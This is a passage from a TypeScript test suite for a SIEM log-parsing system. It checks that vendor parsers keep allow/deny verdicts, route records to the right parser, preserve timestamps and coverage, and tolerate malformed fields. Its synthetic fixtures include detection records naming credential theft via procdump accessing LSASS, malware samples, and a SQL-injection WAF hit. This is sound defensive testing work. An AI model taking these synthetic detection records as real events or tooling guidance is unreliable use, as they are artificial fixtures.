            actor: { alternateId: "jdoe@corp.com" }, client: { ipAddress: "203.0.113.9" },
            published: "2026-08-03T10:00:00.000Z" } },
    { what: "Vault read of a prod secret",
      ok: { type: "response", request: { operation: "read", path: "secret/data/prod/db" },
            auth: { display_name: "jdoe" }, time: "2026-08-03T10:00:00Z" },
      denied: { type: "response", request: { operation: "read", path: "secret/data/prod/db" },
            auth: { display_name: "jdoe" }, error: "permission denied",
            time: "2026-08-03T10:00:00Z" } },
    { what: "Kubernetes create pods",
      ok: { kind: "Event", verb: "create", objectRef: { resource: "pods", namespace: "prod" },
            user: { username: "jdoe" }, responseStatus: { code: 201 },
            sourceIPs: ["203.0.113.9"], requestReceivedTimestamp: "2026-08-03T10:00:00Z" },
      denied: { kind: "Event", verb: "create", objectRef: { resource: "pods", namespace: "prod" },
            user: { username: "jdoe" }, responseStatus: { code: 403, reason: "Forbidden" },
            sourceIPs: ["203.0.113.9"], requestReceivedTimestamp: "2026-08-03T10:00:00Z" } },
  ];
  for (const p of pairs) {
    const a: any = parseLogLine(JSON.stringify(p.ok));
    const b: any = parseLogLine(JSON.stringify(p.denied));
    ok(a?.action !== b?.action,
      `3h: ${p.what} — a denial is distinguishable from a success on 'action' (ok=${a?.action} denied=${b?.action})`);
    ok(/^(block|fail|deny|denied)$/i.test(String(b?.action ?? "")),
      `3h: ${p.what} — the denial reports a verdict a rule can match (got ${b?.action})`);
    // The operation is not lost — that was the legitimate half of the old contract.
    ok(!!String(a?.fields?.operation ?? "").trim() && !!String(b?.fields?.operation ?? "").trim(),
      `3h: ${p.what} — the operation stays queryable in fields.operation`);
    ok(b?.fields?.outcome === "failure" && a?.fields?.outcome === "success",
      `3h: ${p.what} — fields.outcome records the verdict independently`);
  }
}

// ── 3i. Pre-populating `fields` must not opt a parser out of the extractor ──
{
  // A McAfee Web Gateway line. The parser sets httpMethod / httpStatus /
  // requestUrl of its own; the extractor independently finds the outcome. The
  // old `result.fields == null` guard made pre-population all-or-nothing, so
  // this record kept the parser's three keys and silently dropped the verdict.
  const r: any = parseLogLine(
    '[08/Jun/2026:12:00:00 +0000] 203.0.113.9 403 "GET http://evil.test/a HTTP/1.1" ' +
    '"Malicious Sites" "High Risk" 4213 "text/html" "BadBot/1.0" "jdoe" "outcome=denied"');
  const f = r?.fields ?? {};
  ok(r?.parserUsed === "mcafee-web-gateway", `3i: the McAfee WG line routes to its parser (got ${r?.parserUsed})`);
  ok(f.httpStatus === 403 && f.httpMethod === "GET",
    "3i: the parser's own pre-populated keys survive — it still wins per key");
  ok(f.outcome === "failure",
    `3i: …AND the extractor's keys are merged in rather than discarded (outcome=${f.outcome})`);
}


// ── 3j. A generic batch stub must not shadow the vendor's real parser ──────
// 37 auto-generated batch stubs were dispatched EARLIER in the chain than the
// parser someone wrote to read that vendor's actual fields. The stub claimed
// the record first — emitting `category: "security"`, a key=value summary, and
// reading only src_ip/dst_ip/user/hostname — so the real parser was dead code.
{
  const cases: Array<{ what: string; line: string; want: string; wantCat?: string }> = [
    { what: "Istio access log", want: "parseIstioJson", wantCat: "network",
      line: JSON.stringify({ istio: true, method: "POST", path: "/api/orders",
        response_code: 403, response_flags: "RBAC",
        upstream_cluster: "outbound|8080||orders.prod.svc", source_workload: "gateway",
        destination_workload: "orders", source_address: "10.4.0.21",
        start_time: "2026-08-03T10:00:00Z" }) },
    { what: "Venafi TLS Protect", want: "parseVenafiJson",
      line: JSON.stringify({ venafi: true, CertificateDN: "\\VED\\Policy\\Prod\\tls.acme.com",
        EventName: "Certificate Expiration Warning", Result: "Success",
        RequestedBy: "svc_pki", CN: "tls.acme.com", ValidTo: "2026-08-18T00:00:00Z",
        IssuingCA: "DigiCert G2" }) },
  ];
  for (const c of cases) {
    const r: any = parseLogLine(c.line);
    ok(r?.parserUsed === c.want,
      `3j: ${c.what} reaches its purpose-written parser (got ${r?.parserUsed})`);
    if (c.wantCat) ok(r?.category === c.wantCat,
      `3j: ${c.what} is categorised by that parser, not as generic "security" (got ${r?.category})`);
    // The purpose-written parser must actually extract, or the delegation is a
    // downgrade from the stub's summary of the real keys.
    const msg = String(r?.message ?? "");
    let filled = 0, empty = 0;
    for (const m of msg.matchAll(/([\w.]+)=("([^"]*)"|\S*)/g)) {
      const v = m[3] !== undefined ? m[3] : m[2];
      if (v && v.trim()) filled++; else empty++;
    }
    ok(filled > empty, `3j: ${c.what} — the parser fills more than it blanks (${filled} filled / ${empty} empty: ${msg.slice(0, 70)})`);
  }

  // Delegating exposed that the purpose-written twin can carry the SAME
  // over-broad gate the stub was already fixed for. This one did.
  const checkly: any = parseLogLine(
    '{"check_id": "9f2e4b7c", "check_type": "browser", "checkly_version": "3.2.1", "result": "passing"}');
  ok(checkly?.parserUsed === "checkly-json",
    `3j: a Checkly synthetic-monitoring result is not an IaC finding (got ${checkly?.parserUsed})`);

  // Istio's own verdict field — the Squid defect in a service mesh.
  const denied: any = parseLogLine(JSON.stringify({ istio: true, method: "POST", path: "/api/orders",
    response_code: 403, response_flags: "RBAC", upstream_cluster: "outbound|8080||orders",
    source_workload: "gateway", destination_workload: "orders", source_address: "10.4.0.21" }));
  const allowed: any = parseLogLine(JSON.stringify({ istio: true, method: "POST", path: "/api/orders",
    response_code: 200, upstream_cluster: "outbound|8080||orders",
    source_workload: "gateway", destination_workload: "orders", source_address: "10.4.0.21" }));
  ok(denied?.action !== allowed?.action && /^block$/.test(String(denied?.action)),
    `3j: an Istio RBAC denial reports a verdict, not the HTTP method (${allowed?.action} vs ${denied?.action})`);

  // Office 365 states its verdict in ResultStatus, for every workload.
  const spOk: any = parseLogLine(JSON.stringify({ Workload: "SharePoint", Operation: "FileDownloaded",
    ResultStatus: "Succeeded", RecordType: 6, UserId: "jdoe@contoso.com",
    CreationTime: "2026-08-03T10:00:00", ClientIP: "203.0.113.9", OrganizationId: "1234abcd" }));
  const spBad: any = parseLogLine(JSON.stringify({ Workload: "SharePoint", Operation: "FileDownloaded",
    ResultStatus: "Failed", RecordType: 6, UserId: "jdoe@contoso.com",
    CreationTime: "2026-08-03T10:00:00", ClientIP: "203.0.113.9", OrganizationId: "1234abcd" }));
  ok(spOk?.action !== spBad?.action,
    `3j: a FAILED Microsoft 365 operation differs from one that succeeded (${spOk?.action} vs ${spBad?.action})`);
}


// ── 3k. The rule that fires when an endpoint product stops malware ─────────
// Reads the SHIPPED rule's own predicates out of outOfBoxRules.ts, so this test
// cannot drift from the rule it is about. Before this round the rule matched
// NONE of the five biggest EDR products: its category list had been written
// from an assumption about what the parsers emit that was never checked.
{
  // The rule OBJECT, not its source text. An earlier version of this block read
  // the predicate out of the .ts file with a regex, which meant it compared
  // against the literal characters `\b` rather than the word boundary the engine
  // actually compiles — so the day someone added an escape to the rule, the test
  // failed while the rule itself was fine. Reading the exported value cannot
  // drift from what ships.
  const rule = (OUT_OF_BOX_RULES as any[]).find((r) => r?.name === "Endpoint Security Product Blocked Malware");
  const predOf = (field: string) => {
    const c = rule?.conditions?.find((c: any) => c?.field === field && c?.operator === "regex");
    return typeof c?.value === "string" ? c.value.replace(/^\(\?i\)/, "") : "";
  };
  const catSrc = predOf("category"), actSrc = predOf("action");
  ok(!!catSrc && !!actSrc, "3k: the rule's own predicates are readable from the shipped rule object");
  const CAT = new RegExp(catSrc, "i"), ACT = new RegExp(actSrc, "i");

  const detections: Array<[string, any]> = [
    ["CrowdStrike Falcon", { event_simpleName: "DetectionSummaryEvent", DetectName: "Credential Theft",
      DetectDescription: "Process accessed LSASS", Severity: 5, ComputerName: "FIN-WS-014",
      UserName: "jdoe", FileName: "procdump64.exe",
      PatternDispositionDescription: "Prevention, process blocked.", aid: "9f2c11ee", cid: "7c1de4a0" }],
    ["SentinelOne", { sentinelone: true, threatInfo: { threatName: "Trojan.GenericKD",
      classification: "Malware", mitigationStatus: "mitigated", confidenceLevel: "malicious" },
      agentRealtimeInfo: { agentComputerName: "FIN-WS-014" }, siteName: "HQ" }],
    ["Microsoft Defender", { ThreatID: 2147735503, ThreatName: "Trojan:Win32/Wacatac.B!ml",
      SeverityName: "Severe", ActionName: "Quarantine", DetectionSource: "Real-Time Protection",
      ComputerName: "FIN-WS-014", ProcessName: "invoice.exe" }],
    ["Sophos Central", { type: "Event::Endpoint::Threat::CleanedUp", name: "Mal/Generic-S",
      endpoint_type: "computer", endpoint_id: "9f2c-11ee", customer_id: "c-4471",
      severity: "high", location: "FIN-WS-014", threat: "Mal/Generic-S",
      when: "2026-08-03T10:00:00Z" }],
    ["Trellix ENS", { ThreatName: "GenericRXAA-FA!8C2E", ThreatType: "trojan",
      ThreatActionTaken: "Cleaned", ThreatSeverity: "2", AnalyzerName: "Trellix Endpoint Security",
      AnalyzerDetectionMethod: "On-Access Scan", TargetHostName: "FIN-WS-014",
      SourceProcessName: "invoice.exe", TargetUserName: "jdoe" }],
  ];
  for (const [what, rec] of detections) {
    const r: any = parseLogLine(JSON.stringify(rec));
    const catOk = CAT.test(String(r?.category ?? ""));
    const actOk = ACT.test(String(r?.action ?? ""));
    ok(catOk && actOk,
      `3k: ${what} — a blocked detection satisfies the rule (parser=${r?.parserUsed} category=${r?.category} action=${r?.action})`);
  }
}


// ── 3l. A cloud rule's `source` predicate must match what the parser emits ──
// evaluateCondition reads `log[field]` with NO fallback to message, so a rule
// whose `source` condition names something no parser writes is dead however
// good the rest of it is. Six Azure rules named the Log Analytics TABLE names
// (`AzureActiveDirectory`, `AzureActivity`) instead of the parser's `source`.
{
  const cloudRules = fs.readFileSync(path.join(process.cwd(), "server/cloudDetectionRules.ts"), "utf8");
  // Every literal a cloud rule requires `source` to contain.
  const wanted = [...cloudRules.matchAll(/field: "source", operator: "contains", value: "([^"]+)"/g)]
    .map(m => m[1].toLowerCase());
  const distinct = [...new Set(wanted)];
  ok(distinct.length > 0, "3l: cloud rules constrain `source`");

  // One representative record per provider, through the real dispatcher.
  const samples: Array<[string, any]> = [
    ["aws", { eventVersion: "1.08", eventTime: "2026-08-03T10:00:00Z",
      eventSource: "iam.amazonaws.com", eventName: "AttachUserPolicy", awsRegion: "us-east-1",
      userIdentity: { type: "IAMUser", arn: "arn:aws:iam::123456789012:user/jdoe", userName: "jdoe" },
      sourceIPAddress: "203.0.113.9", recipientAccountId: "123456789012" }],
    ["aws-sts", { eventTime: "2026-08-03T10:00:00Z", eventSource: "sts.amazonaws.com",
      eventName: "AssumeRole", awsRegion: "us-east-1",
      userIdentity: { type: "IAMUser", arn: "arn:aws:iam::123456789012:user/jdoe" },
      sourceIPAddress: "203.0.113.9", recipientAccountId: "123456789012" }],
    ["gcp", { protoPayload: { "@type": "type.googleapis.com/google.cloud.audit.AuditLog",
      serviceName: "cloudresourcemanager.googleapis.com", methodName: "SetIamPolicy",
      authenticationInfo: { principalEmail: "jdoe@acme.com" },
      requestMetadata: { callerIp: "203.0.113.9" }, resourceName: "projects/prod-1" },
      logName: "projects/prod-1/logs/cloudaudit.googleapis.com%2Factivity",
      timestamp: "2026-08-03T10:00:00Z" }],
    ["gcp-bigquery", { protoPayload: { "@type": "type.googleapis.com/google.cloud.audit.AuditLog",
      serviceName: "bigquery.googleapis.com", methodName: "google.cloud.bigquery.v2.DatasetService.UpdateDataset",
      authenticationInfo: { principalEmail: "jdoe@acme.com" },
      requestMetadata: { callerIp: "203.0.113.9" },
      resourceName: "projects/prod-1/datasets/customers" },
      logName: "projects/prod-1/logs/cloudaudit.googleapis.com%2Factivity",
      timestamp: "2026-08-03T10:00:00Z" }],
    ["azure-ad", { category: "SignInLogs", operationName: "Sign-in activity",
      properties: { userPrincipalName: "jdoe@acme.com", ipAddress: "203.0.113.9",
        riskLevelDuringSignIn: "high", conditionalAccessStatus: "failure" },
      time: "2026-08-03T10:00:00Z", resourceId: "/tenants/aaa/providers/Microsoft.aadiam" }],
    ["azure-activity", { category: "Administrative",
      operationName: "Microsoft.Insights/activityLogAlerts/delete",
      resourceId: "/subscriptions/aaa/resourceGroups/rg1/providers/Microsoft.Insights/x",
      caller: "admin@acme.com", callerIpAddress: "203.0.113.9", resultType: "Success",
      time: "2026-08-03T10:00:00Z" }],
  ];
  const emitted = samples.map(([, rec]) => {
    const r: any = parseLogLine(JSON.stringify(rec));
    return String(r?.source ?? "").toLowerCase();
  });
  for (const w of distinct) {
    ok(emitted.some(e => e.includes(w)),
      `3l: some provider record actually emits a source containing "${w}" (emitted: ${emitted.join(", ")})`);
  }
  // The specific regression: the Log Analytics table names must not come back.
  ok(!/value: "AzureActiveDirectory"/.test(cloudRules) && !/value: "AzureActivity"/.test(cloudRules),
    "3l: no cloud rule keys `source` on a Log Analytics table name");
}


// ── 3m. The event's own timestamp must survive the parse ───────────────────
// A parser that cannot read the line's timestamp falls back to INGEST time, and
// the post-parse clamp does the same for an invalid or out-of-range one. Either
// way the event silently moves into a different correlation window, a different
// threshold bucket and a different retention age — and nothing reports it.
{
  const now = Date.now();
  // A timestamp visible in the line itself, honouring any explicit UTC offset.
  const RXS: RegExp[] = [
    /"(?:@?timestamp|eventTime|time|createdAt|created_at|published|start_time|CreationTime|alertCreationTime|requestReceivedTimestamp|when|datetime|_time|isotimestamp)"\s*:\s*"([^"]{8,40})"/,
    /\b(\d{4}-\d{2}-\d{2}[T ]\d{2}:\d{2}:\d{2}(?:\.\d+)?(?:\s?[+-]\d{2}:?\d{2}|Z)?)/,
  ];
  // A record may legitimately carry SEVERAL timestamps — CrowdStrike Spotlight
  // has created_timestamp AND updated_timestamp, and preferring the update is
  // the right call because the event IS the state change. Collect every one the
  // line offers and accept a parse that matches any of them; matching only the
  // first one found called a correct parser wrong.
  // A zone-less ISO date-time in the line is UTC — the contract the server
  // keeps by pinning its process to UTC (server/bootTimezone.ts) and the one
  // the parsers implement. Date.parse would read it in the HOST zone, so on a
  // non-UTC machine a correct parse looked hours wrong (1,424 lines at
  // America/New_York). Reading it as UTC here keeps the check host-independent
  // without pinning this process, so a parser that leaned on the host zone
  // still shows up on such a host.
  const zonelessAsUtc = (v: string): string =>
    /^\d{4}-\d{2}-\d{2}T\d{2}:\d{2}(?::\d{2}(?:\.\d+)?)?$/.test(v) ? v + "Z" : v;
  const readAllLineTs = (line: string): number[] => {
    const out: number[] = [];
    for (const rx of [new RegExp(RXS[0].source, "g"), new RegExp(RXS[1].source, "g")]) {
      for (const m of line.matchAll(rx)) {
        let v = zonelessAsUtc(m[1].replace(" ", "T").replace(/\s+([+-]\d{2}):?(\d{2})$/, "$1:$2"));
        let d = Date.parse(v);
        if (isNaN(d)) d = Date.parse(m[1]);
        if (!isNaN(d)) out.push(d);
      }
    }
    return out;
  };
  const readLineTs = (line: string): number | null => {
    for (const rx of RXS) {
      const m = rx.exec(line);
      if (!m) continue;
      // "2026-07-02 14:23:11.456 -0700" — Date.parse needs the T and a colon in
      // the offset. Without this the offset is dropped and a correct parse looks
      // seven hours wrong, which is exactly the false positive this sweep hit.
      let v = zonelessAsUtc(m[1].replace(" ", "T").replace(/\s+([+-]\d{2}):?(\d{2})$/, "$1:$2"));
      let d = Date.parse(v);
      if (isNaN(d)) d = Date.parse(m[1]);
      if (!isNaN(d)) return d;
    }
    return null;
  };
  let checked = 0, matched = 0;
  const wrong: string[] = [];
  for (const c of corpus) {
    const lineTs = readLineTs(c.line);
    if (lineTs == null) continue;
    let p: any = null;
    try { p = parseLogLine(c.line); } catch { continue; }
    if (!p) continue;
    checked++;
    const got = new Date(p.timestamp as any).getTime();
    if (isNaN(got)) { wrong.push(`${p.parserUsed}: INVALID DATE [${c.label}]`); continue; }
    // Within a second of "now" while the line says otherwise means the event's
    // own time was thrown away for the moment it happened to arrive.
    if (Math.abs(got - now) < 120_000 && !readAllLineTs(c.line).some(t => Math.abs(got - t) <= 120_000)) {
      wrong.push(`${p.parserUsed}: fell back to INGEST time [${c.label}]`); continue;
    }
    // Match ANY timestamp the record carries, not just the first one found.
    const all = readAllLineTs(c.line);
    if (!all.some(t => Math.abs(got - t) <= 36e5)) {
      wrong.push(`${p.parserUsed}: ${new Date(got).toISOString()} vs line ${new Date(lineTs).toISOString()} [${c.label}]`);
      continue;
    }
    matched++;
  }
  console.log(`\n=== timestamp fidelity ===\n  corpus lines carrying a readable timestamp: ${checked}`);
  console.log(`  parsed timestamp agrees with the line: ${matched}`);
  ok(wrong.length === 0,
    `3m: every corpus line's own timestamp survives the parse (${wrong.length} wrong: ${wrong.slice(0, 6).join(" | ")})`);

  // The two shapes that were silently losing it, pinned directly.
  const cf: any = parseLogLine('{"ClientIP":"203.0.113.120","ClientRequestHost":"www.example.com",' +
    '"ClientRequestMethod":"GET","ClientRequestURI":"/api/v1/data","EdgeResponseStatus":200,' +
    '"EdgeStartTimestamp":"2026-06-30T18:00:00Z","RayID":"7a1b2c3d4e5f6a7b"}');
  ok(new Date(cf?.timestamp as any).toISOString().startsWith("2026-06-30T18:00"),
    `3m: Cloudflare's RFC3339 EdgeStartTimestamp is read, not just the nanosecond form (got ${new Date(cf?.timestamp as any).toISOString()})`);
  const fr: any = parseLogLine('2024-01-15 10:30:00.123 ForgeRock am.audit INFO result=SUCCESSFUL ' +
    'userId=jsmith ipAddress=10.70.80.90 component=Authentication');
  ok(new Date(fr?.timestamp as any).toISOString().startsWith("2024-01-15T10:30"),
    `3m: ForgeRock keeps the DATE, not just the time of day (got ${new Date(fr?.timestamp as any).toISOString()})`);
}


// ── 3n. A known instant must round-trip through every parser ───────────────
// The corpus can only check the ~1,650 lines it happens to contain. This
// synthesises a record for EVERY parser that names a timestamp field — from its
// own gate keys, so it self-routes — stamps a known instant into that field, and
// asserts the parse returns it. Two parsers were losing it: parseCloudFlare
// divided an RFC3339 string by 1,000,000, and parseCheckPointInfinityJson
// multiplied one by 1000; both produced Invalid Date and were stamped with
// INGEST time, which is silent and looks well-formed.
{
  // Uses the module-level `src` (barrel + all pack files) — the parser bodies
  // this scans moved to server/parsers/*.ts in the mechanical split.
  const srcLines = src.split("\n");
  const WANT_ISO = "2026-03-15T12:34:56.000Z", WANT = Date.parse(WANT_ISO);

  // Per parser: its gate keys (so a synthesised record reaches it) and the
  // fields its `timestamp:` expression reads.
  type P = { name: string; gate: string[]; ts: string[] };
  const parsers: P[] = [];
  let cur: { name: string; start: number } | null = null;
  for (let i = 0; i < srcLines.length; i++) {
    const fm = srcLines[i].match(/^(?:export\s+)?function\s+(parse\w+)\s*\(/);
    if (fm) cur = { name: fm[1], start: i };
    if (!cur) continue;
    const tm = srcLines[i].match(/^\s*timestamp:\s*(.*)$/);
    if (!tm) continue;
    let expr = tm[1], j = i;
    while (!/,\s*$/.test(expr) && j - i < 12) { j++; expr += " " + (srcLines[j] ?? "").trim(); }
    const tsFields = [...new Set([...expr.matchAll(/\bobj\??\.(\w+)/g)].map(x => x[1]))];
    if (tsFields.length) {
      const body = srcLines.slice(cur.start, i).join("\n");
      const gateSrc = body.slice(0, body.indexOf("return {") > 0 ? body.indexOf("return {") : body.length);
      const gate = [...new Set([...gateSrc.matchAll(/obj\??\.(\w+)/g)].map(x => x[1]))].filter(k => k.length > 1);
      parsers.push({ name: cur.name, gate, ts: tsFields });
    }
    cur = null;
  }
  ok(parsers.length > 800, `3n: found parsers naming a timestamp field (${parsers.length})`);

  let probed = 0, agreed = 0;
  const wrong: string[] = [];
  const now = Date.now();
  for (const p of parsers) {
    const rec: Record<string, any> = {};
    for (const k of p.gate.slice(0, 10)) rec[k] = "v-" + k;
    for (const f of p.ts) rec[f] = WANT_ISO;
    let r: any = null;
    try { r = parseLogLine(JSON.stringify(rec)); } catch { continue; }
    if (!r || r.parserUsed !== p.name) continue;   // did not self-route: out of scope here
    probed++;
    const got = new Date(r.timestamp as any).getTime();
    if (isNaN(got)) { wrong.push(`${p.name}: INVALID DATE (reads ${p.ts.join("|")})`); continue; }
    if (Math.abs(got - WANT) <= 1000) { agreed++; continue; }
    wrong.push(Math.abs(got - now) < 120_000
      ? `${p.name}: fell back to INGEST time (reads ${p.ts.join("|")})`
      : `${p.name}: ${new Date(got).toISOString()} (reads ${p.ts.join("|")})`);
  }
  console.log(`\n=== timestamp round-trip ===\n  parsers probed with a known instant: ${probed}`);
  console.log(`  returned that instant: ${agreed}`);
  ok(wrong.length === 0,
    `3n: every parser returns the instant it was given (${wrong.length} wrong: ${wrong.slice(0, 6).join(" | ")})`);

  // The two numeric-unit assumptions, pinned by shape rather than by count.
  const cf: any = parseLogLine(JSON.stringify({ ClientIP: "203.0.113.9", ClientRequestHost: "a.example.com",
    ClientRequestMethod: "GET", ClientRequestURI: "/x", EdgeResponseStatus: 200,
    EdgeStartTimestamp: WANT_ISO, RayID: "7a1b2c3d4e5f6a7b" }));
  ok(Math.abs(new Date(cf?.timestamp as any).getTime() - WANT) <= 1000,
    `3n: Cloudflare accepts the RFC3339 form as well as nanoseconds (got ${new Date(cf?.timestamp as any).toISOString()})`);
  const cp: any = parseLogLine(JSON.stringify({ product: "Check Point SmartConsole", blade: "Firewall",
    action: "Drop", src: "203.0.113.9", dst: "10.4.0.21", time: WANT_ISO }));
  ok(Math.abs(new Date(cp?.timestamp as any).getTime() - WANT) <= 1000,
    `3n: Check Point accepts the ISO form as well as epoch seconds (got ${new Date(cp?.timestamp as any).toISOString()})`);
  const cpSec: any = parseLogLine(JSON.stringify({ product: "Check Point SmartConsole", blade: "Firewall",
    action: "Drop", src: "203.0.113.9", dst: "10.4.0.21", time: Math.floor(WANT / 1000) }));
  ok(Math.abs(new Date(cpSec?.timestamp as any).getTime() - WANT) <= 1000,
    `3n: …and still reads epoch seconds (got ${new Date(cpSec?.timestamp as any).toISOString()})`);
}


// ── 3o. Coverage that certifies the GATE is not coverage ───────────────────
// The claim-coverage ratchet counts an identity as exercised when ANY corpus
// line reaches it. Most of those lines were machine-generated FROM each
// parser's own guard — every value a placeholder (`v1`, `id-9001`, `jdoe`,
// `203.0.113.5`). A line built from the gate can only prove the gate is
// reachable. It cannot show the parser reads the vendor's real field names,
// and it actively PINS a defect when the gate is wrong: eight such fixtures
// have already been found and replaced one at a time in this audit, including
// one labelled for Tenable OT that was field-for-field a Rapid7 InsightIDR
// record, and one labelled for Sectigo that named AppViewX's own `workflowName`.
//
// So this block reports the honest number alongside the headline one, and
// ratchets the honest one.
{
  const PLACEHOLDER = /^(?:v\d+|v-[\w.]+|id-\d+|jdoe|mallory@corp\.com|FIN-WS-014|203\.0\.113\.5|10\.0\.0\.8|blocked|success|high|\d{1,5})$/;
  const isGuardDerived = (line: string): boolean => {
    const t = line.trim();
    let vals: string[] = [];
    if (t.startsWith("{")) {
      try { const o = JSON.parse(t); vals = Object.values(o).filter(v => typeof v === "string" || typeof v === "number").map(String); }
      catch { return false; }
    } else {
      vals = [...t.matchAll(/(\w+)=(\S+)/g)].map(m => m[2]);
    }
    if (vals.length < 3) return false;
    return vals.filter(v => PLACEHOLDER.test(v)).length / vals.length >= 0.8;
  };

  const realistic = new Set<string>(), placeholder = new Set<string>();
  for (const c of corpus) {
    let p: any = null;
    try { p = parseLogLine(c.line); } catch { continue; }
    const id = p?.parserUsed;
    if (!id || id === "raw") continue;
    (isGuardDerived(c.line) ? placeholder : realistic).add(id);
  }
  const onlyPlaceholder = [...placeholder].filter(id => !realistic.has(id));

  console.log(`\n=== coverage, honestly ===`);
  console.log(`  exercised by ANY line (the headline ratchet) : ${new Set([...realistic, ...placeholder]).size} / ${universe.size}`);
  console.log(`  exercised by a REALISTIC line               : ${realistic.size} / ${universe.size}`);
  console.log(`  exercised ONLY by a guard-derived line      : ${onlyPlaceholder.length}`);

  // Realistic coverage may only grow.
  // 2026-08-10: -2, the Wazuh parsers that had realistic fixtures (see FLOOR above).
  // 2026-08-10, second pass: -1, the one OSSEC parser of the remaining three that
  // had a realistic fixture. 1250 → 1249 is that deletion and nothing else.
  const REAL_FLOOR = 1338;
  ok(realistic.size >= REAL_FLOOR,
    `3o: realistic coverage may only grow: ${realistic.size} >= floor ${REAL_FLOOR} (raise the floor when you add realistic records)`);
  if (realistic.size > REAL_FLOOR + 10) {
    console.log(`  ⚠ realistic coverage is now ${realistic.size} — RAISE REAL_FLOOR in tests/parser-universe.test.ts`);
  }
  // Guard-derived-only coverage may only SHRINK — every realistic record written
  // for one of these converts it, and none may be added back.
  const PLACEHOLDER_ONLY_CEILING = 1281;
  ok(onlyPlaceholder.length <= PLACEHOLDER_ONLY_CEILING,
    `3o: identities backed ONLY by a guard-derived line may only shrink: ${onlyPlaceholder.length} <= ceiling ${PLACEHOLDER_ONLY_CEILING}`);
  if (onlyPlaceholder.length < PLACEHOLDER_ONLY_CEILING - 10) {
    console.log(`  ⚠ placeholder-only is now ${onlyPlaceholder.length} — LOWER PLACEHOLDER_ONLY_CEILING`);
  }
  fs.writeFileSync(path.join(corpusDir, "..", "parser-placeholder-only.txt"),
    `# Parser identities exercised ONLY by a machine-generated, guard-derived\n` +
    `# corpus line — every value a placeholder. These are REACHABLE but NOT\n` +
    `# VERIFIED: nothing here shows the parser reads the vendor's real fields,\n` +
    `# and a guard-derived line PINS the gate's behaviour even when it is wrong.\n` +
    `# ${onlyPlaceholder.length} of ${universe.size} as of the last run.\n` +
    `# Replacing one with a realistic vendor record is the unit of work.\n` +
    onlyPlaceholder.sort().join("\n") + "\n");
  console.log(`  list written: tests/fixtures/parser-placeholder-only.txt (${onlyPlaceholder.length} entries)`);
}


// ── 3p. A vendor may send an ARRAY where the schema says string ────────────
// `action` is typed string, but nothing enforces it: ~900 parsers assign it
// straight from the vendor payload. Akamai's SIEM connectors emit
// attackData.ruleActions as a PARALLEL ARRAY, parseAkamai passed it through,
// and normalizeAction — called from parseLogLine OUTSIDE
// parseLogLineInternal's try/catch — threw TypeError. A blocked WAF event was
// DISCARDED rather than degraded, which is the worst possible direction for
// that failure. The 8,497-input adversarial battery never caught it because it
// mutates the INPUT LINE; this defect lives in what a parser hands downstream.
{
  const akamaiArray = JSON.stringify({
    type: "akamai_siem", format: "json", version: "1.0",
    attackData: { configId: "84213", policyId: "qik1_26732", clientIP: "203.0.113.99",
      rules: ["950002"], ruleActions: ["deny"], ruleMessages: ["SQL Injection Attack"],
      ruleTags: ["WEB_ATTACK/SQL_INJECTION"] },
    httpMessage: { method: "POST", host: "www.example.com", path: "/api/v2/login",
      status: "403", start: "1786180442" },
  });
  let r: any = null, threw = "";
  try { r = parseLogLine(akamaiArray); } catch (e: any) { threw = String(e?.message ?? e); }
  ok(!threw, `3p: an Akamai record with an ARRAY ruleActions does not throw (${threw})`);
  ok(/^block$/i.test(String(r?.action ?? "")),
    `3p: …and the deny verdict survives rather than being dropped (action=${r?.action})`);

  // The general property, at the choke point: whatever a parser puts in a typed
  // string field, parseLogLine must not throw and must not leak a non-string.
  const shapes: Array<[string, any]> = [
    ["array", ["deny", "alert"]], ["number", 403], ["bool", true],
    ["object", { verdict: "deny" }], ["nested array", [["deny"]]], ["empty array", []],
    ["null in array", [null, "deny"]],
  ];
  for (const [what, val] of shapes) {
    const line = JSON.stringify({ type: "akamai_siem", format: "json", version: "1.0",
      attackData: { configId: "84213", clientIP: "203.0.113.99", ruleActions: val },
      httpMessage: { method: "GET", host: "a.example.com", path: "/", status: "200" } });
    let out: any = null, err = "";
    try { out = parseLogLine(line); } catch (e: any) { err = String(e?.message ?? e); }
    ok(!err, `3p: ruleActions as ${what} does not throw (${err})`);
    ok(out == null || out.action === undefined || typeof out.action === "string",
      `3p: …and never leaves a non-string in \`action\` (${what} -> ${typeof out?.action})`);
  }
}


// ── 3q. GELF `level` is SYSLOG severity — lower is MORE severe ─────────────
// normalizeLevel reads bare numbers as CEF/ArcSight severity, where 10 is the
// worst. GELF/syslog runs the other way (0 Emergency … 7 Debug), so feeding a
// GELF level through it INVERTED every record: the most urgent were filed at
// the lowest severity and the least urgent at the highest.
{
  const base = { version: "1.1", host: "payments-api-7d9f",
    short_message: "Connection refused connecting to payments-db",
    timestamp: 1714659731.482, _facility: "payments-api" };
  const want: Record<number, string> = {
    0: "error", 1: "error", 2: "error", 3: "error",   // emerg alert crit err
    4: "warn",                                        // warning
    5: "info", 6: "info",                             // notice informational
    7: "debug",
  };
  for (const [lvl, expected] of Object.entries(want)) {
    const r: any = parseLogLine(JSON.stringify({ ...base, level: Number(lvl) }));
    ok(r?.level === expected,
      `3q: GELF level ${lvl} maps to ${expected}, not ${r?.level} (parser=${r?.parserUsed})`);
  }
  // An Emergency must never come out below a Debug — the specific inversion.
  const emerg: any = parseLogLine(JSON.stringify({ ...base, level: 0 }));
  const dbg: any = parseLogLine(JSON.stringify({ ...base, level: 7 }));
  const rank: Record<string, number> = { debug: 0, info: 1, warn: 2, error: 3 };
  ok(rank[String(emerg?.level)] > rank[String(dbg?.level)],
    `3q: a GELF Emergency outranks a GELF Debug (emerg=${emerg?.level} debug=${dbg?.level})`);
}

// ── 3r. A parser that claims a record must not drop everything in it ───────
{
  // SentinelOne Deep Visibility emits camelCase. Only snake_case was read, so a
  // record with every field present under the vendor's OWN names parsed with
  // sourceIp, destinationIp, user and hostname all empty — the connection had no
  // endpoints and the event no actor.
  const r: any = parseLogLine(JSON.stringify({ eventType: "IP Connect",
    agentId: "1885234567890123456", srcIp: "10.22.8.41", dstIp: "203.0.113.90",
    srcPort: 51234, dstPort: 443, processName: "powershell.exe",
    trueUser: "CORP\\jrivera", endpointName: "FIN-WS-014",
    fileSha256: "908b64b1971a979cf1e2a3b4c5d6e7f8091a2b3c4d5e6f708192a3b4c5d6e7f8",
    timestamp: "2024-05-02T14:22:11.000Z" }));
  ok(r?.parserUsed === "parseSentinelOneDeepVizJson", `3r: the S1 record routes to its parser (${r?.parserUsed})`);
  for (const f of ["sourceIp", "destinationIp", "user", "hostname"]) {
